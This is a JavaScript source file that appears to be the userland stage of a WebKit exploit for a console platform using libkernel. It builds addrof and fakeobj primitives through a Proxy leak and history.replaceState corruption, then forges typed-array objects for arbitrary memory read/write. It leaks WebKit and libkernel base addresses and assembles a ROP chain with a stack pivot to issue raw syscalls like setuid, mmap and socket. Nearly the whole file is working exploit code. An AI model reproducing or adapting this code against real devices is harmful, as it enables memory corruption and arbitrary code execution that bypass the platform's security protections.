//#region Constants
const fn = {};
const structs = new Map();
const STRUCT_TYPE_SIZES = {
  Int8: 1,
  Uint8: 1,
  Int16: 2,
  Uint16: 2,
  Int32: 4,
  Uint32: 4,
  Int64: 8,
  Uint64: 8,
};

let webkit_base;
let libkernel_base;
let syscall_wrapper;
//#endregion
//#region Classes
class SyscallError extends Error {
  constructor(message) {
    super(message);
    this.name = 'SyscallError';
  }
}

class Stack {
  constructor(size) {
    if (size % 8 !== 0) {
      throw new Error('Invalid stack size, not aligned by 8 bytes');
    }

    if (size < 0x1000) {
      throw new Error('Invalid stack size, minimal size is 0x1000 to init ROP');
    }

    this.view = new DataView(new ArrayBuffer(size));
    this.reset();
  }

  reset() {
    new Uint8Array(this.view.buffer).fill(0);
    this.offset = this.view.byteLength;
  }

  get sp() {
    return this.view.buffer.data().add(this.offset);
  }

  prepare(insts, frame) {
    this.reset();

    for (let i = insts.length - 1; i >= 0; i--) {
      if (this.offset < 8) {
        throw new Error('Stack full !!');
      }

      let inst = insts[i];

      switch (typeof inst) {
        case 'number':
          inst = new BInt(inst);
          break;
        case 'string':
          if (typeof frame === 'undefined') {
            throw new Error('Unable to resolve symbol without frame !!');
          }

          inst = frame.instof(inst);
          break;
        default:
          if (!(inst instanceof BInt)) {
            throw new Error(`Invalid inst of type ${typeof inst}`);
          }
      }

      this.offset -= 8;
      this.view.setBInt(this.offset, inst, true);
    }
  }
}

class Frame {
  constructor(list) {
    if (!Array.isArray(list)) {
      throw new Error('Input frame is not an array !!');
    }

    if (list.length === 0) {
      throw new Error('Empty frame length !!');
    }

    this.view = new DataView(new ArrayBuffer(list.length * 8));

    for (let i = 0; i < list.length; i++) {
      const name = list[i];

      if (typeof name !== 'string') {
        throw new TypeError(`${name} not a string !!`);
      }

      if (name in this) {
        throw new Error(`Duplicated local variable ${name} !!`);
      }

      this[name] = i;
    }
  }

  reset() {
    new Uint8Array(this.view.buffer).fill(0);
  }

  instof(name) {
    let as_value = false;

    if (name.startsWith('[') && name.endsWith(']')) {
      name = name.slice(1, -1);
      as_value = true;
    }

    if (name in this) {
      return as_value ? this.get_value(name) : this.addrof(name);
    }

    throw new Error(`${name} not in frame !!`);
  }

  addrof(name) {
    if (!(name in this)) {
      throw new Error(`${name} not in frame !!`);
    }

    return this.view.buffer.data().add(this[name] * 8);
  }

  get_value(name) {
    if (!(name in this)) {
      throw new Error(`${name} not in frame !!`);
    }

    return this.view.getBInt(this[name] * 8, true);
  }

  set_value(name, value) {
    if (!(name in this)) {
      throw new Error(`${name} not in frame !!`);
    }

    this.view.setBInt(this[name] * 8, value, true);
  }

  valueof(insts, name) {
    insts.push(`[${name}]`);
  }

  store(insts, name) {
    if (!(name in this)) {
      throw new Error(`${name} not in frame !!`);
    }

    insts.push(webkit_base.add(impl.wk_POP_RDI_RET));
    insts.push(name);
    insts.push(webkit_base.add(impl.wk_MOV_QWORD_PTR_RDI_RAX_RET));
  }
}

class NativeFunction {
  constructor(input, ret) {
    this.ret = ret;

    if (input instanceof BInt) {
      this.addr = input;
    } else if (typeof input === 'number') {
      this.id = input;
    }
  }

  async invoke(...args) {
    if (args.length > 6) {
      throw new Error('More than 6 arguments is not supported !!');
    }

    rop.reset();

    rop.frame.set_value('rip', this.addr ?? syscall_wrapper);
    rop.frame.set_value('rax', this.id ?? 0);

    const ctx = [];
    const regs = ['rdi', 'rsi', 'rdx', 'rcx', 'r8', 'r9'];

    for (let i = 0; i < regs.length; i++) {
      const reg = regs[i];

      let value = args[i] ?? 0;

      switch (typeof value) {
        case 'number':
          break;
        case 'string':
          value = value.cstr();
          ctx.push(value);
          break;
        default:
          if (!(value instanceof BInt)) {
            throw new Error(`Invalid value of type ${typeof value} at arg ${i}`);
          }
      }

      rop.frame.set_value(reg, value);
    }

    rop.execute();

    await Promise.resolve();

    while (ctx.length > 0) {
      mem.free(ctx.pop());
    }

    let result;
    if (this.ret) {
      result = rop.frame.get_value('rax');

      switch (this.ret) {
        case 'bint':
          break;
        case 'number':
          result = result.i;
          break;
        case 'string':
          result = String.from(result);
          break;
        default:
          throw new Error(`Unsupported return type ${this.ret}`);
      }
    }

    return result;
  }
}

class Struct {
  constructor(name, fields) {
    if (!Array.isArray(fields)) {
      throw new Error('Input fields is not an array !!');
    }

    if (fields.length === 0) {
      throw new Error('Empty fields array !!');
    }

    if (structs.has(name)) {
      return structs.get(name);
    }

    let offset = 0;
    let alignof = 1;

    this.name = name;
    this.fields = {};

    for (const field of fields) {
      if (field.name in this.fields) {
        throw new Error(`Duplicated field name ${field.name} !!`);
      }

      const { size, align } = Struct.type_info(field.type);
      const count = field.count ?? 1;

      field.offset = offset = offset.alignUp(align);
      offset += size * count;
      alignof = Math.max(alignof, align);

      this.fields[field.name] = field;
    }

    this.sizeof = offset.alignUp(alignof);
    this.alignof = alignof;

    structs.set(this.name, this);
  }

  new(addr) {
    const instance = { addr: addr ?? mem.alloc(this.sizeof), struct: this };

    return new Proxy(instance, {
      get: (target, prop) => {
        if (prop in target) return target[prop];

        if (typeof prop === 'string' && !isNaN(prop)) {
          const i = Number(prop);
          return target.struct.new(target.addr.add(i * target.struct.sizeof));
        }

        const field = target.struct.fields[prop];
        if (!field) return undefined;

        let type = field.type;
        let addr = target.addr.add(field.offset);

        if (type.endsWith('*')) {
          type = type.slice(0, -1);
          addr = arw.view(target.addr).getBInt(field.offset, true);
        }

        const struct = structs.get(type);
        if (struct) {
          return struct.new(addr);
        }

        switch (type) {
          case 'Int8':
            return arw.view(addr).getInt8(0, true);
          case 'Uint8':
            return arw.view(addr).getUint8(0, true);
          case 'Int16':
            return arw.view(addr).getInt16(0, true);
          case 'Uint16':
            return arw.view(addr).getUint16(0, true);
          case 'Int32':
            return arw.view(addr).getInt32(0, true);
          case 'Uint32':
            return arw.view(addr).getUint32(0, true);
          case 'Int64':
          case 'Uint64':
            return arw.view(addr).getBInt(0, true);
          default:
            throw new Error(`Invalid type ${field.type}`);
        }
      },
      set: (target, prop, value) => {
        const field = target.struct.fields[prop];
        if (!field) return undefined;

        let type = field.type;
        const addr = target.addr.add(field.offset);

        if (type.endsWith('*')) {
          if (!(value instanceof BInt)) {
            throw new Error('Value is not a pointer');
          }

          arw.view(target.addr).setBInt(field.offset, value, true);
          return true;
        }

        const struct = structs.get(type);
        if (struct) {
          if (!value.hasOwnProperty('addr')) {
            throw new Error('Value is not a Struct');
          }

          mem.copy(addr, value.addr, struct.sizeof);
          return true;
        }

        switch (type) {
          case 'Int8':
            arw.view(addr).setInt8(0, value, true);
            break;
          case 'Uint8':
            arw.view(addr).setUint8(0, value, true);
            break;
          case 'Int16':
            arw.view(addr).setInt16(0, value, true);
            break;
          case 'Uint16':
            arw.view(addr).setUint16(0, value, true);
            break;
          case 'Int32':
            arw.view(addr).setInt32(0, value, true);
            break;
          case 'Uint32':
            arw.view(addr).setUint32(0, value, true);
            break;
          case 'Int64':
          case 'Uint64':
            arw.view(addr).setBInt(0, value, true);
            break;
          default:
            throw new Error(`Invalid type ${field.type}`);
        }

        return true;
      },
    });
  }

  static type_info(type) {
    if (type.endsWith('*')) {
      return { size: 8, align: 8 };
    }

    const struct = structs.get(type);
    if (struct) {
      return { size: struct.sizeof, align: struct.alignof };
    }

    const size = STRUCT_TYPE_SIZES[type];
    if (!size) {
      throw new Error(`Invalid primitive type ${type}`);
    }

    return { size, align: size };
  }
}
//#endregion
//#region Objects
const mem = {
  allocs: new Set(),
  alloc_buffer(len) {
    const ab = new ArrayBuffer(len);
    this.allocs.add(ab);
    return ab;
  },
  alloc(len) {
    return this.alloc_buffer(len).data();
  },
  free(ab) {
    return this.allocs.delete(ab);
  },
  copy(dst, src, len) {
    const src_u8 = new Uint8Array(ArrayBuffer.from(src, len));
    const dst_u8 = new Uint8Array(ArrayBuffer.from(dst, len));

    dst_u8.set(src_u8);
  },
  bset(addr, len, value = 0) {
    const u8 = new Uint8Array(ArrayBuffer.from(addr, len));
    u8.fill(value);
  },
  strlen(addr, max = 0x7fff) {
    const u8 = new Uint8Array(ArrayBuffer.from(addr, max));

    const len = u8.indexOf(0);
    if (len === -1) {
      throw new Error('not null-terminated string !!');
    }

    return len;
  },
};

const arw = {
  leak: { obj: 0 },
  leak_addr: undefined,
  master: new Uint32Array(6),
  victim: new DataView(new ArrayBuffer(0x30)),
  init() {
    function addrof(...objs) {
      class Leaker {
        leak() {
          return super.foo;
        }
      }

      Leaker.prototype.__proto__ = new Proxy(
        {},
        {
          get(target, propertyName, receiver) {
            return receiver;
          },
        },
      );

      const { leak } = Leaker.prototype;

      const scope = (() => leak())();

      const getter = () => {};

      for (let i = 0; i < 0x10000; i++) {
        getter[i] = i;
      }

      for (let i = 0; i < objs.length; i++) {
        getter[i] = objs[i];
      }

      Object.defineProperty(scope, 'a', { get: getter, configurable: true });
      const leak_symbol = Object(scope.a);
      const leak_str = leak_symbol.toString().slice(7);

      const addrs = new Array(objs.length);
      const view = new DataView(new ArrayBuffer(8));

      for (let i = 0; i < objs.length; i++) {
        for (let j = 0; j < 4; j++) {
          const c = leak_str.charCodeAt(i * 4 + j);

          view.setUint8(j * 2, c & 0xff);
          view.setUint8(j * 2 + 1, c >> 8);
        }

        addrs[i] = view.getBInt(0, true);
      }

      return addrs;
    }

    function fakeobj(addr) {
      const crafted = new Array(0x10000);
      const spray = new Array(crafted.length - 3);

      let i = 0;
      spray[i++] = BigInt(1);
      spray[i++] = new ArrayBuffer(0x400000);
      spray[i++] = new ArrayBuffer(0x400000);
      for (; i < spray.length; i++) {
        spray[i] = {};
      }

      crafted[0] = spray;
      crafted[1] = {};
      crafted[2] = crafted;
      crafted[crafted.length - 6] = -64000;

      const spray_1_u32 = new Uint32Array(spray[1]);
      const spray_2_u32 = new Uint32Array(spray[2]);

      for (let j = 0; j < spray_1_u32.length; j += 2) {
        spray_1_u32[j] = addr.lo;
        spray_1_u32[j + 1] = addr.hi;
      }

      spray_2_u32.set(spray_1_u32);

      history.replaceState(crafted, '');
      const corrupted = history.state;

      if (corrupted.length !== 0x50001) {
        throw new Error('fakeobj failed !!');
      }

      history.replaceState(null, '');

      return corrupted[2];
    }

    const jscell_view = new DataView(new ArrayBuffer(8));

    jscell_view.setInt32(0, 0x80, true);
    jscell_view.setUint8(4, 0, true);
    jscell_view.setUint8(5, 0x2c, true);
    jscell_view.setUint8(6, 6, true);
    jscell_view.setUint8(7, 1, true);

    const container = make_fake_container(jscell_view.getFloat64(0, true));
    const [leak_addr, master_addr, victim_addr, container_addr] = addrof(arw.leak, arw.master, arw.victim, container);

    arw.leak_addr = leak_addr;

    const fake_addr = container_addr.add(0x10);

    const fake = fakeobj(fake_addr);
    const dummy = new Uint32Array(7);

    const results = new Array(2);
    for (let i = 0; i < results.length; i++) {
      const arr = i == 0 ? fake : dummy;
      results[i] = arr[6];
    }

    if (results[0] !== arw.victim.byteLength) {
      throw new Error('Unexpected victim length !!');
    }

    for (let i = 0; i < 2; i++) {
      const arr = i == 0 ? fake : dummy;

      arr[4] = master_addr.lo;
      arr[5] = master_addr.hi;
    }

    make_master(victim_addr);

    arw.master.buffer;

    const dummy_addr = arw.addrof(dummy);

    const dummy_jscell = arw.view(dummy_addr).getBInt(0, true);

    arw.view(fake_addr).setBInt(0, dummy_jscell, true);

    fix_victim();
  },
  view(addr) {
    if (addr.eq(0)) {
      throw new Error('Empty addr !!');
    }

    this.master[4] = addr.lo;
    this.master[5] = addr.hi;

    return this.victim;
  },
  addrof(obj) {
    this.leak.obj = obj;
    return this.view(this.leak_addr).getBInt(0x10, true);
  },
};

const rop = {
  stack: undefined,
  frame: undefined,
  insts: [],
  init() {
    const math_expm1_addr = arw.addrof(Math.expm1);

    const m_executableOrRareData = arw.view(math_expm1_addr).getBInt(0x18, true);

    const m_function = arw.view(m_executableOrRareData).getBInt(impl.wk_JSFunction_m_function, true);

    webkit_base = m_function.sub(impl.wk_expm1_builtin);

    const _error_addr = arw.view(webkit_base).getBInt(impl.wk___imp___error, true);

    libkernel_base = _error_addr.sub(impl.lk__error);
    syscall_wrapper = libkernel_base.add(impl.lk_close + 7);

    rop.stack = new Stack(0x2000);
    rop.frame = new Frame([
      'org_rip_addr',
      'org_ptr_addr',
      'org_rip_val',
      'org_ptr_val',
      'rsp',
      'rax',
      'rip',
      'rdi',
      'rsi',
      'rdx',
      'rcx',
      'r8',
      'r9',
    ]);

    rop.insts.push(webkit_base.add(impl.wk_POP_RAX_RET));
    rop.frame.valueof(rop.insts, 'rax');

    rop.insts.push(webkit_base.add(impl.wk_POP_RDI_RET));
    rop.frame.valueof(rop.insts, 'rdi');

    rop.insts.push(webkit_base.add(impl.wk_POP_RSI_RET));
    rop.frame.valueof(rop.insts, 'rsi');

    rop.insts.push(webkit_base.add(impl.wk_POP_RDX_RET));
    rop.frame.valueof(rop.insts, 'rdx');

    rop.insts.push(webkit_base.add(impl.wk_POP_RCX_RET));
    rop.frame.valueof(rop.insts, 'rcx');

    rop.insts.push(webkit_base.add(impl.wk_POP_R8_RET));
    rop.frame.valueof(rop.insts, 'r8');

    rop.insts.push(webkit_base.add(impl.wk_POP_R9_RET));
    rop.frame.valueof(rop.insts, 'r9');

    rop.frame.valueof(rop.insts, 'rip');

    rop.frame.store(rop.insts, 'rax');

    rop.insts.push(webkit_base.add(impl.wk_POP_RAX_RET));
    rop.frame.valueof(rop.insts, 'org_rip_val');
    rop.insts.push(webkit_base.add(impl.wk_POP_RDI_RET));
    rop.frame.valueof(rop.insts, 'org_rip_addr');
    rop.insts.push(webkit_base.add(impl.wk_MOV_QWORD_PTR_RDI_RAX_RET));

    rop.insts.push(webkit_base.add(impl.wk_POP_RAX_RET));
    rop.frame.valueof(rop.insts, 'org_ptr_val');
    rop.insts.push(webkit_base.add(impl.wk_POP_RDI_RET));
    rop.frame.valueof(rop.insts, 'org_ptr_addr');
    rop.insts.push(webkit_base.add(impl.wk_MOV_QWORD_PTR_RDI_RAX_RET));

    rop.insts.push(webkit_base.add(impl.wk_POP_RBP_RET));
    rop.frame.valueof(rop.insts, 'rsp');
    rop.insts.push(webkit_base.add(impl.wk_POP_RAX_RET));
    rop.insts.push(0);
    rop.insts.push(webkit_base.add(impl.wk_LEAVE_RET));

  },
  reset() {
    this.stack.reset();
    this.frame.reset();
  },
  execute() {
    const global_this_addr = arw.addrof(globalThis);
    const js_global_object_addr = arw.view(global_this_addr).getBInt(0x10, true);
    const m_vm = arw.view(js_global_object_addr).getBInt(0x38, true);

    const pivot = function () {
      const rbp = arw.view(m_vm).getBInt(impl.wk_JSGlobalObject_m_vm_topEntryFrame, true);

      const original_ret_addr = rbp.add(8);
      const original_ptr_addr = rbp.add(0x10);
      const original_ret = arw.view(rbp).getBInt(8, true);
      const original_ptr = arw.view(rbp).getBInt(0x10, true);

      rop.frame.set_value('rsp', rbp);
      rop.frame.set_value('org_rip_addr', original_ret_addr);
      rop.frame.set_value('org_ptr_addr', original_ptr_addr);
      rop.frame.set_value('org_rip_val', original_ret);
      rop.frame.set_value('org_ptr_val', original_ptr);

      rop.stack.prepare(rop.insts, rop.frame);

      const sp = rop.stack.sp;
      arw.view(rbp).setBInt(8, webkit_base.add(impl.wk_POP_RSP_RET), true);
      arw.view(rbp).setBInt(0x10, sp, true);
    };

    pivot();
  },
};
//#endregion
//#region Functions
fn.read = new NativeFunction(0x3, 'bint');
fn.write = new NativeFunction(0x4, 'bint');
fn.close = new NativeFunction(0x6, 'number');
fn.getpid = new NativeFunction(0x14, 'number');
fn.setuid = new NativeFunction(0x17, 'number');
fn.ioctl = new NativeFunction(0x36, 'number');
fn.munmap = new NativeFunction(0x49, 'number');
fn.fcntl = new NativeFunction(0x5c, 'number');
fn.socket = new NativeFunction(0x61, 'number');
fn.socketpair = new NativeFunction(0x87, 'number');
fn.sysctl = new NativeFunction(0xca, 'number');
fn.rtprio_thread = new NativeFunction(0x1d2, 'number');
fn.mmap = new NativeFunction(0x1dd, 'bint');
fn.cpuset_setaffinity = new NativeFunction(0x1e8, 'number');
fn.jitshm_create = new NativeFunction(0x215, 'number');
fn.pipe2 = new NativeFunction(0x2af, 'number');

function ab_impl(ab) {
  const ab_addr = arw.addrof(ab);

  return arw.view(ab_addr).getBInt(0x10, true);
}

function ab_data(ab) {
  return arw.view(ab_impl(ab)).getBInt(impl.wk_ArrayBuffer_m_contents_m_data, true);
}

function ab_fake(ab, addr, len) {
  const view = arw.view(ab_impl(ab));

  view.setBInt(0, 2, true);
  view.setBInt(impl.wk_ArrayBuffer_m_contents_m_data, addr, true);
  view.setBInt(impl.wk_ArrayBuffer_m_contents_m_sizeInBytes, len, true);
  view.setBInt(impl.wk_ArrayBuffer_m_contents_m_maxByteLength, len, true);
}

function make_fake_container(jscell) {
  const container = {
    jscell: jscell,
    butterfly: null,
    vector: arw.victim,
    length: true,
    byteOffset: null,
    mode: null,
  };

  delete container.butterfly;
  delete container.byteOffset;
  delete container.mode;

  return container;
}

function make_master(victim_addr) {
  arw.victim.setBInt(0x10, victim_addr, true);
  arw.victim.setBInt(impl.wk_TypedArray_m_byteOffset, 0, true);
  arw.victim.setBInt(impl.wk_TypedArray_m_mode, 0x30, true);
}

function fix_victim() {
  const victim_addr = arw.addrof(arw.victim);

  arw.view(victim_addr).setInt32(0x18, -1, true);
}

function userland_main() {
  arw.init();
  rop.init();
}
//#endregion
